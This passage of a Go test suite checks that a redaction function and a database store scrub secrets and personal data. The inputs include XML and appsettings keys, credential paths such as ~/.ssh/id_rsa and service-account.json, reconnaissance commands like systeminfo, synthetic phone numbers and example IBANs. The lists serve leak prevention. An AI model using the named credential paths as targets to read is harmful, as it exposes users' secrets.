		{"xml password", `<password>xmlsecret1</password>`, []string{"xmlsecret1"}},
		{"xml token", `<token>xmlsecret2</token>`, []string{"xmlsecret2"}},
		{"xml api-key", `<api-key>xmlsecret3</api-key>`, []string{"xmlsecret3"}},
		{"xml secret", `<secret>xmlsecret4</secret>`, []string{"xmlsecret4"}},
		{"xml credential", `<credential>xmlsecret5</credential>`, []string{"xmlsecret5"}},
		{"xml auth", `<auth>xmlsecret6</auth>`, []string{"xmlsecret6"}},
		{"xml anidado", `<config><password attr="x">xmlsecret7</password></config>`, []string{"xmlsecret7"}},
		{"xml namespace", `<ns:password>xmlsecret8</ns:password>`, []string{"xmlsecret8"}},
		{"xml segmentado", `<db-password>xmlsecret9</db-password>`, []string{"xmlsecret9"}},
		{"xml camel", `<accessToken>xmlsecret10</accessToken>`, []string{"xmlsecret10"}},
		{"xml mayusculas", `<Password>xmlsecret11</Password>`, []string{"xmlsecret11"}},
		{"xml cdata", `<password><![CDATA[xmlsecret12]]></password>`, []string{"xmlsecret12"}},
		{"xml sin cerrar", `<password>xmlsecret13`, []string{"xmlsecret13"}},
		{"xml autocerrado attr", `<token value="xmlsecret14"/>`, []string{"xmlsecret14"}},
		{"xml entidad", `&lt;password&gt;xmlsecret15&lt;/password&gt;`, []string{"xmlsecret15"}},
		{"xml entidad anidado", `&lt;config&gt;&lt;token&gt;xmlsecret16&lt;/token&gt;&lt;/config&gt;`, []string{"xmlsecret16"}},
		{"xml username", `<username>alice.smith</username>`, []string{"alice.smith"}},
		{"xml birth date", `<birth_date>1990-01-15</birth_date>`, []string{"1990-01-15"}},
		{"xml dob", `<dob>1990-01-15</dob>`, []string{"1990-01-15"}},
		{"appsettings", `<add key="api_key" value="appsettingssecret1"/>`, []string{"appsettingssecret1"}},
		{"appsettings inverso", `<add value="appsettingssecret2" key="client_secret"/>`, []string{"appsettingssecret2"}},
		{"home config credentials", `$HOME/.config/app/credentials`, []string{"$HOME", ".config", "credentials"}},
		{"home documents", `$HOME/Documents/secret.txt`, []string{"$HOME", "secret.txt"}},
		{"home llaves ssh", `${HOME}/.ssh/id_rsa`, []string{"HOME", "id_rsa"}},
		{"xdg config", `$XDG_CONFIG_HOME/app/config.toml`, []string{"XDG_CONFIG_HOME", "config.toml"}},
		{"env powershell", `$env:APPDATA\app\config.json`, []string{"APPDATA", "config.json"}},
		{"userprofile documents", `%USERPROFILE%\Documents\secret.txt`, []string{"USERPROFILE", "secret.txt"}},
		{"appdata", `%APPDATA%\app\config.json`, []string{"APPDATA", "config.json"}},
		{"localappdata", `%LOCALAPPDATA%\Temp\cache.bin`, []string{"LOCALAPPDATA", "cache.bin"}},
		{"home windows", `%HOME%\secret.txt`, []string{"%HOME%", "secret.txt"}},
		{"temp windows", `%TEMP%\a.txt %TMP%\b.txt`, []string{"%TEMP%", "%TMP%", "a.txt", "b.txt"}},
		{"programfiles", `%ProgramFiles%\app\app.exe`, []string{"ProgramFiles", "app.exe"}},
		{"programfiles x86", `%ProgramFiles(x86)%\app\app.exe`, []string{"ProgramFiles", "app.exe"}},
		{"systemroot", `%SystemRoot%\System32\cmd.exe`, []string{"SystemRoot", "cmd.exe"}},
		{"windir slash", `%windir%/System32/config`, []string{"windir", "System32"}},
		{"userprofile slash", `%USERPROFILE%/Documents/secret.txt`, []string{"USERPROFILE", "secret.txt"}},
		{"userprofile espacios", `%USERPROFILE%\My Documents\secret file.txt`, []string{"USERPROFILE", "Documents", "secret file"}},
		{"home espacios", `$HOME/My Documents/secret.txt`, []string{"$HOME", "Documents", "secret.txt"}},
		{"service account json", `service-account.json`, []string{"service-account"}},
		{"service account path", `config/service-account.json`, []string{"service-account"}},
		{"firebase adminsdk", `firebase-adminsdk-abc123.json`, []string{"firebase-adminsdk"}},
		{"app credentials json", `app-credentials.json`, []string{"credentials.json"}},
		{"systeminfo desnudo", `systeminfo`, []string{"systeminfo"}},
		{"ipconfig desnudo", `ipconfig`, []string{"ipconfig"}},
		{"systeminfo al final", `ejecuta systeminfo`, []string{"systeminfo"}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := RedactJevText(tc.in)
			for _, forbidden := range tc.forbidden {
				if strings.Contains(got, forbidden) {
					t.Fatalf("quedó %q en %q (entrada %q)", forbidden, got, tc.in)
				}
			}
		})
	}
}

// Birth dates, formatted phones and IBANs must not survive, including
// siblings; short legitimate numbers must.
func TestRedactionBirthPhoneIBANLeaksAndSiblings(t *testing.T) {
	cases := []struct {
		name      string
		in        string
		forbidden []string
	}{
		{"birth_date", `birth_date=1990-01-15`, []string{"1990-01-15"}},
		{"dob", `dob=1990-01-15`, []string{"1990-01-15"}},
		{"date_of_birth", `date_of_birth: 1990-01-15`, []string{"1990-01-15"}},
		{"birthDate camel", `birthDate=1990-01-15`, []string{"1990-01-15"}},
		{"dateOfBirth camel", `dateOfBirth=1990-01-15`, []string{"1990-01-15"}},
		{"birth_date json", `{"birth_date":"1990-01-15"}`, []string{"1990-01-15"}},
		{"dob json", `{"dob":"1990-01-15"}`, []string{"1990-01-15"}},
		{"dob json escapado", `{\"dob\":\"1990-01-15\"}`, []string{"1990-01-15"}},
		{"birth_date espacio", `birth_date 1990-01-15`, []string{"1990-01-15"}},
		{"dob espacio", `dob 1990-01-15`, []string{"1990-01-15"}},
		{"birth_date query", `https://app.example/x?birth_date=1990-01-15&ok=1`, []string{"1990-01-15"}},
		{"dob pct", `dob%3D1990-01-15`, []string{"1990-01-15"}},
		{"fecha nacimiento", `fecha_de_nacimiento=1990-01-15`, []string{"1990-01-15"}},
		{"data nascimento", `data_de_nascimento=1990-01-15`, []string{"1990-01-15"}},
		{"telefono br intl", `+55 51 99999-8888`, []string{"99999-8888", "51"}},
		{"telefono br intl parentesis", `+55 (51) 99999-8888`, []string{"99999-8888"}},
		{"telefono br parentesis", `(51) 99999-8888`, []string{"99999-8888"}},
		{"telefono br ddd", `51 99999-8888`, []string{"99999-8888"}},
		{"telefono br fijo", `(51) 3333-4444`, []string{"3333-4444"}},
		{"telefono br movil desnudo", `99999-8888`, []string{"99999-8888"}},
		{"telefono intl desnudo", `+551999998888`, []string{"551999998888"}},
		{"telefono us", `+1 415 555 0132`, []string{"415", "0132"}},
		{"telefono us parentesis", `(415) 555-0132`, []string{"555-0132"}},
		{"telefono uk", `+44 20 7946 0958`, []string{"7946", "0958"}},
		{"telefono es", `+34 612 34 56 78`, []string{"612", "56 78"}},
		{"telefono guiones", `+55-51-99999-8888`, []string{"99999-8888"}},
		{"telefono prefijo 00", `0055 51 99999-8888`, []string{"0055", "99999-8888"}},
		{"telefono 0800", `0800 123 4567`, []string{"0800", "4567"}},
		{"telefono contexto", `telefone: 51999998888`, []string{"51999998888"}},
		{"dos telefonos seguidos", `+55 51 99999-8888 (51) 99999-8888`, []string{"+55", "99999", "8888"}},
		{"telefono y ano", `+55 51 99999-8888`, []string{"+55", "99999"}},
		{"telefono contexto phone number", `phone number: 4155550132`, []string{"4155550132"}},
		{"whatsapp wa.me", `wa.me/5519999988888`, []string{"5519999988888"}},
		{"iban desnudo", `DE89370400440532013000`, []string{"DE89370400440532013000"}},
		{"iban espacios", `DE89 3704 0044 0532 0130 00`, []string{"DE89", "3704", "0130"}},
		{"iban minusculas", `de89370400440532013000`, []string{"de89370400440532013000"}},
		{"iban gb", `GB29 NWBK 6016 1331 9268 19`, []string{"GB29", "NWBK", "9268"}},
		{"iban fr", `FR1420041010050500013M02606`, []string{"FR1420041010050500013M02606"}},
		{"iban be palabra despues", `BE68 5390 0754 7034 bank`, []string{"BE68", "5390", "7034"}},
		{"iban clave", `iban=DE89370400440532013000`, []string{"DE89370400440532013000"}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := RedactJevText(tc.in)
			for _, forbidden := range tc.forbidden {
				if strings.Contains(got, forbidden) {
					t.Fatalf("quedó %q en %q (entrada %q)", forbidden, got, tc.in)
				}
			}
		})
	}
}

// Minor observations: legitimate phrases around the new patterns survive.
func TestRedactionPreservesMinorObservationPhrases(t *testing.T) {
	for _, in := range []string{
		"ssh key authentication guide",
		"ssh config file location",
		"ssh tunnel setup",
		"output of systeminfo",
		"systeminfo vs ipconfig",
		"passport renewal appointment",
		"passport appointment tomorrow",
		"$HOME",
		"%USERPROFILE%",
		"<author>alice</author>",
		"<tokenizer>fast</tokenizer>",
		"adobe reader update",
		`{"adobe":"reader"}`,
		"dob policy review",
		"birth_date field is required",
		"phone number policy",
		"tel 1234",
		"versión 1.2.3 puerto 8080 año 2026 fecha 2026-12-19 código 123456 pedido 12345",
		"100% de descuento en 2026",
		"50% increase/decrease ratio",
		"$x/y ratio",
		"precio $5/day",
		"version AB12 3456 7890 1234 build",
		"DE00370400440532013000",
		"guarda en %APPDATA%\\app\\config.json por favor",
		"revisa $HOME/.config/app/credentials cuando puedas",
	} {
		got := RedactJevText(in)
		switch in {
		case "guarda en %APPDATA%\\app\\config.json por favor":
			if got != "guarda en [REDACTADO] por favor" {
				t.Errorf("ruta env en frase: %q -> %q", in, got)
			}
		case "revisa $HOME/.config/app/credentials cuando puedas":
			if got != "revisa [REDACTADO] cuando puedas" {
				t.Errorf("ruta env en frase: %q -> %q", in, got)
			}
		default:
			if got != in {
				t.Errorf("texto legítimo redactado: %q -> %q", in, got)
			}
		}
	}
	if got := RedactJevText("ssh user@host.example.com"); got != "[REDACTADO]" {
		t.Fatalf("ssh user@host no redactado: %q", got)
	}
	if got := RedactJevText("passport BR1234567"); strings.Contains(got, "BR1234567") {
		t.Fatalf("passport <valor> se reabrió: %q", got)
	}
}

// Malformed legacy rows carrying XML/env/birth/phone/IBAN patterns must
// fall on Open in events/attempts/learning/reviews/assistant/security.
func TestLegacyMalformedXMLPhoneIBANFallOnOpen(t *testing.T) {
	ctx := context.Background()
	path := filepath.Join(t.TempDir(), "nexus.db")
	store, err := Open(path)
	if err != nil {
		t.Fatal(err)
	}
	payload := `{"question":"<password>xmlsecret1</password> <token>xmlsecret2</token> $HOME/.config/app/credentials %USERPROFILE%\Documents\secret.txt birth_date=1990-01-15 dob=1990-01-15 +55 51 99999-8888 DE89370400440532013000 DE89 3704 0044 0532 0130 00 service-account.json systeminfo",`
	nowRaw := stamp(time.Now().UTC())
	stmts := []struct {
		query string
		args  []any
	}{
		{`INSERT INTO telemetry_events(id,project_id,run_id,step_id,session_id,kind,actor,ref_id,decision,created_at) VALUES(?,?,?,?,?,?,?,?,?,?)`,
			[]any{"ev-" + payload, payload, payload, payload, payload, payload, payload, payload, payload, nowRaw}},
		{`INSERT INTO telemetry_step_attempts(id,run_id,step_id,project_id,plan_id,status,model_used,created_at) VALUES(?,?,?,?,?,?,?,?)`,
			[]any{"at-" + payload, payload, payload, payload, payload, payload, payload, nowRaw}},
		{`INSERT INTO jev_learning_outcomes(decision_id,decision_type,project_id,question,options,choice,created_at) VALUES(?,?,?,?,?,?,?)`,
			[]any{"learn-" + payload, "step", payload, payload, payload, payload, nowRaw}},
		{`INSERT INTO telemetry_plan_reviews(id,plan_id,project_id,record,created_at) VALUES(?,?,?,?,?)`,
			[]any{"review-" + payload, payload, payload, payload, nowRaw}},
		{`INSERT INTO assistant_permission_audits(id,project_id,session_id,record,created_at) VALUES(?,?,?,?,?)`,
			[]any{"assist-" + payload, payload, payload, payload, nowRaw}},
		{`INSERT INTO security_permission_audits(id,project_id,run_id,step_id,session_id,request_id,record,human_decision,created_at,updated_at) VALUES(?,?,?,?,?,?,?,?,?,?)`,
			[]any{"sec-" + payload, payload, payload, payload, payload, payload, payload, payload, nowRaw, nowRaw}},
	}
	for _, st := range stmts {
		if _, err := store.db.ExecContext(ctx, st.query, st.args...); err != nil {
			t.Fatal(err)
		}
	}
	if err := store.Close(); err != nil {
		t.Fatal(err)
	}
	store, err = Open(path)
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()
	queries := []string{
		`SELECT id || project_id || run_id || step_id || session_id || kind || actor || ref_id || decision FROM telemetry_events`,
		`SELECT id || run_id || step_id || project_id || plan_id || status || model_used FROM telemetry_step_attempts`,
		`SELECT decision_id || project_id || question || options || choice FROM jev_learning_outcomes`,
		`SELECT id || plan_id || project_id || record FROM telemetry_plan_reviews`,
		`SELECT id || project_id || session_id || record FROM assistant_permission_audits`,
		`SELECT id || project_id || run_id || step_id || session_id || request_id || record || human_decision FROM security_permission_audits`,
	}
	forbidden := []string{
		"xmlsecret1", "xmlsecret2", "$HOME", "USERPROFILE", "secret.txt",
		"1990-01-15", "99999-8888", "DE89370400440532013000", "3704",
		"service-account", "systeminfo",
	}
	for _, q := range queries {
		raw := dumpTableText(t, store, q)
		for _, f := range forbidden {
			if strings.Contains(raw, f) {
				t.Fatalf("legacy malformado conservó %q con %s: %s", f, q, raw)
			}
		}
	}
}
